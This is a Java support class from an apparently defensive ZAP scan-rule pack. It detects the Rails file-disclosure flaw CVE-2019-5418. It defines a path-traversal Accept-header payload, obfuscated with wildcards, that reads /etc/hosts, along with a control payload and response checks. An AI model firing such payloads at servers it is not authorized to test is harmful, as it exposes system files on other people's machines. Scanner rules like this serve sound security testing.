/*
 * CrimsonRules - Additional Active Scan Rules for ZAP.
 *
 * Renico Koen / Crimson Wall / 2026
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.crimsonwall.crimsonrules.support;

/** CVE-2019-5418 Rails file disclosure payloads and verification logic. */
public final class RailsSupport {

    public static final String DISCLOSURE_ACCEPT =
            "../../../../../../../../../../../e*c/h*s*s{{";
    public static final String CONTROL_ACCEPT =
            "../../../../../../../../../../../e*c/h*z*z{{";
    private static final String HOSTS_INDICATOR = "127.0.0.1";

    private RailsSupport() {}

    public static boolean isDisclosed(String baselineBody, String attackBody) {
        if (baselineBody == null || attackBody == null) {
            return false;
        }
        return !baselineBody.contains(HOSTS_INDICATOR) && attackBody.contains(HOSTS_INDICATOR);
    }

    public static boolean isVerified(String controlBody) {
        return controlBody != null && !controlBody.contains(HOSTS_INDICATOR);
    }
}
